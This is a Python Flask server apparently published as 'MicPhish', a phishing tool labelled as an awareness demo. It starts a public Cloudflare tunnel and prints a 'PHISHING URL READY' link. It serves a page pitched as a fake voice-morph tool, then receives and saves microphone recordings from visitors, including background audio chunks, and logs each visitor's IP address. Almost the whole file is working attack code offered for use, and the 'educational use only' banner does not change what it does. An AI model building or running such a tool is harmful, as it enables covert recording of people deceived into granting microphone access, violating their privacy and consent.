#!/usr/bin/env python3
"""
MicPhish - Microphone Audio Capture Awareness Demo
Educational purposes only.
"""

import os
import re
import platform
import shutil
import subprocess
import threading
import time
from datetime import datetime
from flask import Flask, request, jsonify, render_template

app = Flask(__name__)

RECORDINGS_DIR = 'recordings'
os.makedirs(RECORDINGS_DIR, exist_ok=True)
recording_count = [0]

# ── GOLDMINE Colors ─────────────────────────────────────────────
GD  = '\033[1;33m'
G2  = '\033[0;33m'
WH  = '\033[1;97m'
DM  = '\033[0;37m'
YL  = '\033[1;93m'
RD  = '\033[1;91m'
CY  = '\033[1;96m'
RS  = '\033[0m'
BD  = '\033[1m'
BL  = '\033[5m'


def ts():
    return time.strftime('%H:%M:%S')


def log(msg, level='info'):
    icons = {
        'info':  f'{G2}[{GD}*{G2}]{RS}',
        'ok':    f'{G2}[{GD}+{G2}]{RS}',
        'warn':  f'{G2}[{YL}!{G2}]{RS}',
        'error': f'{G2}[{RD}ERR{G2}]{RS}',
    }
    icon = icons.get(level, icons['info'])
    print(f"{DM}[{ts()}]{RS} {icon} {WH}{msg}{RS}")


def get_w():
    cols = shutil.get_terminal_size(fallback=(80, 24)).columns
    return max(60, min(120, cols - 4))


def ansi_len(s):
    return len(re.sub(r'\033\[[0-9;]*m', '', s))


def gd_top():
    w = get_w()
    print(f"{G2}  ◆{'─'*w}◆{RS}")

def gd_sep(label=''):
    w = get_w()
    if label:
        tag = f" // {label} "
        line = '─' * ((w - len(tag)) // 2)
        print(f"{G2}  {line}{GD}{tag}{G2}{line}─{RS}")
    else:
        print(f"{G2}  {'─'*w}{RS}")

def gd_bot():
    w = get_w()
    print(f"{G2}  ◆{'─'*w}◆{RS}")

def gd_title(text):
    w     = get_w()
    inner = f"  {GD}{BD}>> {text}{RS}"
    pad   = w - ansi_len(inner) + 2
    print(f"{G2}  │{inner}{' '*max(0,pad)}{G2}│{RS}")

def gd_row(label, value, color=None):
    w  = get_w()
    c  = color or WH
    vw = w - 22
    v  = str(value)[:vw]
    inner = f"  {G2}{label:<13}{DM}::{RS}  {c}{v}{RS}"
    pad   = w - ansi_len(inner) + 2
    print(f"{G2}  │{inner}{' '*max(0,pad)}{G2}│{RS}")


def detect_arch():
    machine = platform.machine().lower()
    if 'aarch64' in machine or 'arm64' in machine:
        return 'aarch64'
    elif 'x86_64' in machine or 'amd64' in machine:
        return 'amd64'
    elif 'armv7' in machine or 'arm' in machine:
        return 'arm'
    return 'amd64'


def install_cloudflared():
    arch = detect_arch()
    url_map = {
        'aarch64': 'https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-linux-arm64',
        'amd64':   'https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-linux-amd64',
        'arm':     'https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-linux-arm',
    }
    try:
        subprocess.run(['wget', '-q', '-O', '/tmp/cloudflared', url_map[arch]], check=True)
        subprocess.run(['chmod', '+x', '/tmp/cloudflared'], check=True)
        subprocess.run(['sudo', 'mv', '/tmp/cloudflared', '/usr/local/bin/cloudflared'], check=True)
        log("cloudflared installed!", 'ok')
        return True
    except subprocess.CalledProcessError as e:
        log(f"Install failed: {e}", 'error')
        return False


def ensure_cloudflared():
    result = subprocess.run(['which', 'cloudflared'], capture_output=True)
    if result.returncode == 0:
        return True
    log("cloudflared not found — installing...", 'warn')
    return install_cloudflared()


def radar_frame(i):
    frames = [
        ["  . . . . .", "  . . | . .", "  . - + - .", "  . . | . .", "  . . . . ."],
        ["  . . . . .", "  . . / . .", "  . . + . .", "  . . . \\ .", "  . . . . ."],
        ["  . . . . .", "  . . . . .", "  . - + - .", "  . . . . .", "  . . . . ."],
        ["  . . . . .", "  . \\ . . .", "  . . + . .", "  . . . / .", "  . . . . ."],
    ]
    for line in frames[i % 4]:
        print(f"  {GD}{line}{RS}")


def boot_sequence():
    import random
    steps = [
        "LOADING AUDIO ENGINE",
        "INITIALIZING MIC CAPTURE",
        "SETTING UP FLASK SERVER",
        "PREPARING RECORDINGS DIR",
        "DETECTING SYSTEM ARCH",
        "CHECKING CLOUDFLARED",
        "LOADING MICPHISH ENGINE",
    ]
    for i, step in enumerate(steps):
        os.system('clear')
        print()
        radar_frame(i)
        print(f"\n  {GD}{BD}◆ MICPHISH — BOOT SEQUENCE ◆{RS}\n")
        for j, s in enumerate(steps):
            if j < i:
                print(f"  {G2}[{GD}+{G2}]{RS} {DM}{s:<35}{GD} OK{RS}")
            elif j == i:
                print(f"  {G2}[{YL}>{G2}]{RS} {WH}{s:<35}{YL} LOADING...{RS}")
            else:
                print(f"  {DM}[ ] {s}{RS}")
        time.sleep(random.uniform(0.08, 0.18))
    time.sleep(0.3)
    os.system('clear')
    print(f"\n  {GD}{BD}◆◆ SYSTEM READY — GOLDMINE ACTIVE ◆◆{RS}\n")
    time.sleep(0.6)
    os.system('clear')


def print_banner():
    arch = detect_arch()
    print(f"""
{GD}{BD}  ███╗   ███╗██╗ ██████╗██████╗ ██╗  ██╗██╗███████╗██╗  ██╗
  ████╗ ████║██║██╔════╝██╔══██╗██║  ██║██║██╔════╝██║  ██║
  ██╔████╔██║██║██║     ██████╔╝███████║██║███████╗███████║
  ██║╚██╔╝██║██║██║     ██╔═══╝ ██╔══██║██║╚════██║██╔══██║
  ██║ ╚═╝ ██║██║╚██████╗██║     ██║  ██║██║███████║██║  ██║
  ╚═╝     ╚═╝╚═╝ ╚═════╝╚═╝     ╚═╝  ╚═╝╚═╝╚══════╝╚═╝  ╚═╝{RS}
""")
    gd_top()
    gd_row('TOOL',    'MICPHISH v1.0',                  GD)
    gd_row('METHOD',  'FAKE VOICE MORPH / MIC CAPTURE', WH)
    gd_row('ARCH',    arch.upper(),                     CY)
    gd_row('STATUS',  '[ ACTIVE ]',                     YL)
    gd_row('WARNING', 'EDUCATIONAL USE ONLY',           RD)
    gd_bot()
    print()


def start_cloudflared():
    if not ensure_cloudflared():
        log("Could not start tunnel", 'error')
        return
    log("Starting Cloudflare tunnel...", 'info')
    try:
        process = subprocess.Popen(
            ['cloudflared', 'tunnel', '--url', 'http://localhost:5000'],
            stderr=subprocess.PIPE,
            stdout=subprocess.PIPE
        )
        for line in process.stderr:
            decoded = line.decode('utf-8', errors='ignore')
            match = re.search(r'https://[a-z0-9\-]+\.trycloudflare\.com', decoded)
            if match:
                url = match.group(0)
                print()
                gd_top()
                gd_title('PHISHING URL READY')
                gd_sep()
                gd_row('URL', url, GD)
                gd_bot()
                print()
                break
    except Exception as e:
        log(f"Tunnel error: {e}", 'error')


@app.after_request
def add_cors(response):
    response.headers['Access-Control-Allow-Origin'] = '*'
    response.headers['Access-Control-Allow-Headers'] = 'Content-Type'
    response.headers['Access-Control-Allow-Methods'] = 'GET, POST, OPTIONS'
    return response


@app.route('/')
def index():
    return render_template('index.html')


@app.route('/audio', methods=['POST', 'OPTIONS'])
def audio():
    if request.method == 'OPTIONS':
        return jsonify({'status': 'ok'})
    try:
        if 'audio' not in request.files:
            log("No file received", 'error')
            return jsonify({'status': 'error'}), 400

        audio_file = request.files['audio']
        original   = audio_file.filename or 'recording.wav'
        is_bg      = original.startswith('bg_')
        prefix     = 'bg' if is_bg else 'manual'
        label      = 'BG CHUNK' if is_bg else 'MANUAL REC'

        timestamp = datetime.now().strftime('%Y%m%d_%H%M%S')
        recording_count[0] += 1
        filename = f"{RECORDINGS_DIR}/{prefix}_{timestamp}_{recording_count[0]}.wav"

        audio_file.save(filename)
        size_kb = os.path.getsize(filename) // 1024

        print()
        gd_top()
        gd_title(f"MIC CAPTURE #{recording_count[0]} — {label}")
        gd_sep('CAPTURE INFO')
        gd_row('TIMESTAMP', datetime.now().strftime('%Y-%m-%d %H:%M:%S'), CY)
        gd_row('TYPE',      label,   GD if is_bg else YL)
        gd_row('IP',        request.remote_addr, WH)
        gd_sep('FILE')
        gd_row('SAVED AS',  filename,  GD)
        gd_row('SIZE',      f"{size_kb} KB", WH)
        gd_bot()
        print()

        return jsonify({'status': 'ok'})

    except Exception as e:
        log(f"Audio error: {e}", 'error')
        return jsonify({'status': 'error', 'msg': str(e)}), 500


if __name__ == '__main__':
    boot_sequence()
    print_banner()

    log("Initializing MicPhish...", 'info')
    time.sleep(0.2)
    log(f"Architecture: {detect_arch().upper()}", 'ok')
    time.sleep(0.2)
    log(f"Recordings: {os.path.abspath(RECORDINGS_DIR)}", 'ok')
    time.sleep(0.2)
    log("Flask binding to 0.0.0.0:5000", 'ok')
    time.sleep(0.2)

    cf_thread = threading.Thread(target=start_cloudflared, daemon=True)
    cf_thread.start()

    time.sleep(0.5)
    log("Waiting for Cloudflare tunnel...", 'info')
    print()

    app.run(host='0.0.0.0', port=5000, debug=False)
